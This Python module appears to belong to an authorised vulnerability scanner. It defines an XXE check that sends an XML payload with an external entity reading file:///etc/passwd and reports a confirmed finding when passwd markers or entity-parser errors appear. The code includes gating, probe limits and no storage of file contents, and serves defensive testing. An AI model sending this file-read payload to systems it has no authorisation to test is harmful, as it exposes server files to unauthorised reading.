"""XML External Entity (XXE) injection detection.

Detection principle: POST a minimal XML document containing a DOCTYPE with an
external entity that reads a well-known local file (file:///etc/passwd).
Confirmation requires the known file marker ("root:x:" / "root:*:") to appear
in the response while absent from baseline.

A secondary signal — an XML parser error that explicitly references external
entity handling (e.g. "failed to load external entity") — confirms the parser
PROCESSES external entities even when content isn't returned.

SAFETY & OPERATIONAL GUARANTEES:
- Disabled by default; requires checks.xxe.enabled + authorization.acknowledged.
- READ-ONLY: the only entity URI used is file:///etc/passwd (world-readable
  proof file). No outbound HTTP/ftp entity URIs, no parameter entities, no
  billion-laughs expansion payloads.
- At most 2 XML POST probes per target.
- Evidence stores only the technique and marker name — file contents and
  response bodies are NEVER stored.
"""

import uuid

from challenger.checks.base import Check, CheckContext, CheckResult, make_error_finding
from challenger.checks.injection_common import get_baseline_response, injection_gates
from challenger.models import Confidence, Finding, FindingStatus, Observation, Severity

_FILE_READ_XML = (
    b'<?xml version="1.0" encoding="UTF-8"?>'
    b'<!DOCTYPE challenger [<!ENTITY challenger SYSTEM "file:///etc/passwd">]>'
    b"<challenger>&challenger;</challenger>"
)

_ENTITY_ERROR_SIGNATURES: tuple[str, ...] = (
    "failed to load external entity",
    "external entity",
    "saxparseexception",
    "xmlsyntaxerror",
    "entity not defined",
    "parser error :",
)

_PASSWD_MARKERS: tuple[str, ...] = ("root:x:", "root:*:")

_XML_HEADERS = [("Content-Type", "application/xml")]


class XXECheck(Check):
    """XXE confirmation check.

    Kill-chain phase: exploitation_confirmation — returned file content is
    proof the XML parser resolved an attacker-defined external entity.
    """

    name: str = "xxe"
    required: bool = False

    def run(self, ctx: CheckContext) -> CheckResult:
        cfg = getattr(ctx.config.checks, "xxe", None)
        gated = injection_gates(ctx, self.name, cfg)
        if gated is not None:
            return gated

        baseline, err = get_baseline_response(ctx, self.name)
        if err is not None:
            return err
        baseline_text = baseline.body.decode("utf-8", errors="replace")
        baseline_lower = baseline_text.lower()

        observations: list[Observation] = []
        findings: list[Finding] = []

        obs_id = f"{ctx.run_id}-obs-xxe-{uuid.uuid4().hex[:6]}"
        finding_id = f"{ctx.run_id}-find-xxe"
        stable_key = "xxe"

        try:
            probe = ctx.transport.request(
                "POST", ctx.target, headers=_XML_HEADERS, body=_FILE_READ_XML
            )
        except Exception as exc:
            err_obs = Observation(
                id=obs_id,
                run_id=ctx.run_id,
                check=self.name,
                kind="xxe_probe_error",
                evidence={"error": str(exc)},
                timestamp=ctx.current_iso_timestamp,
            )
            observations.append(err_obs)
            findings.append(
                make_error_finding(
                    ctx,
                    check_name=self.name,
                    reason_code="probe_request_failed",
                    message=f"XXE probe failed: {exc}",
                    observation_ids=[obs_id],
                )
            )
            return CheckResult(observations=observations, findings=findings)

        probe_text = probe.body.decode("utf-8", errors="replace")
        probe_lower = probe_text.lower()

        marker_hit = next(
            (m for m in _PASSWD_MARKERS if m in probe_lower and m not in baseline_lower),
            None,
        )
        entity_error = (
            next(
                (s for s in _ENTITY_ERROR_SIGNATURES if s in probe_lower and s not in baseline_lower),
                None,
            )
            if marker_hit is None
            else None
        )

        obs = Observation(
            id=obs_id,
            run_id=ctx.run_id,
            check=self.name,
            kind="xxe_probe_result",
            evidence={
                "file_marker_detected": marker_hit is not None,
                "entity_error_signature": entity_error,
                "probe_status": probe.status_code,
            },
            timestamp=ctx.current_iso_timestamp,
        )
        observations.append(obs)

        if marker_hit is not None:
            findings.append(
                Finding(
                    id=finding_id,
                    run_id=ctx.run_id,
                    check=self.name,
                    status=FindingStatus.confirmed,
                    severity=Severity.high,
                    confidence=Confidence.high,
                    rationale=(
                        "XML document with an external entity pointing to file:///etc/passwd returned "
                        "the known passwd-file marker in the response, absent from baseline. The XML "
                        "parser resolved the attacker-defined entity — XXE confirmed. Read-only proof; "
                        "file contents were not stored. (CWE-611)"
                    ),
                    verification_predicate="external_entity_file_content_returned == True",
                    observation_ids=[obs_id],
                    reason_code="xxe_file_content_returned",
                    timestamp=ctx.current_iso_timestamp,
                    rule_id="xxe_external_entity",
                    target_origin=ctx.target.origin,
                    stable_key=stable_key,
                )
            )
        elif entity_error is not None:
            findings.append(
                Finding(
                    id=finding_id,
                    run_id=ctx.run_id,
                    check=self.name,
                    status=FindingStatus.confirmed,
                    severity=Severity.medium,
                    confidence=Confidence.medium,
                    rationale=(
                        f"XML parser error referencing external entity handling ('{entity_error}') "
                        "appeared only after the DOCTYPE probe — the parser processes external entities "
                        "even though file content was not returned. (CWE-611)"
                    ),
                    verification_predicate="external_entity_processed == True",
                    observation_ids=[obs_id],
                    reason_code="xxe_entity_processed",
                    timestamp=ctx.current_iso_timestamp,
                    rule_id="xxe_external_entity",
                    target_origin=ctx.target.origin,
                    stable_key=stable_key,
                )
            )
        else:
            findings.append(
                Finding(
                    id=finding_id,
                    run_id=ctx.run_id,
                    check=self.name,
                    status=FindingStatus.rejected,
                    severity=None,
                    confidence=Confidence.high,
                    rationale=(
                        "No external entity resolution evidence (no file markers, no entity parser "
                        "errors); this does not show the endpoint is safe — it may not accept XML."
                    ),
                    verification_predicate="external_entity_resolution_evidence == False",
                    observation_ids=[obs_id],
                    reason_code="no_xxe_evidence",
                    timestamp=ctx.current_iso_timestamp,
                    rule_id="xxe_external_entity",
                    target_origin=ctx.target.origin,
                    stable_key=stable_key,
                )
            )

        return CheckResult(observations=observations, findings=findings)
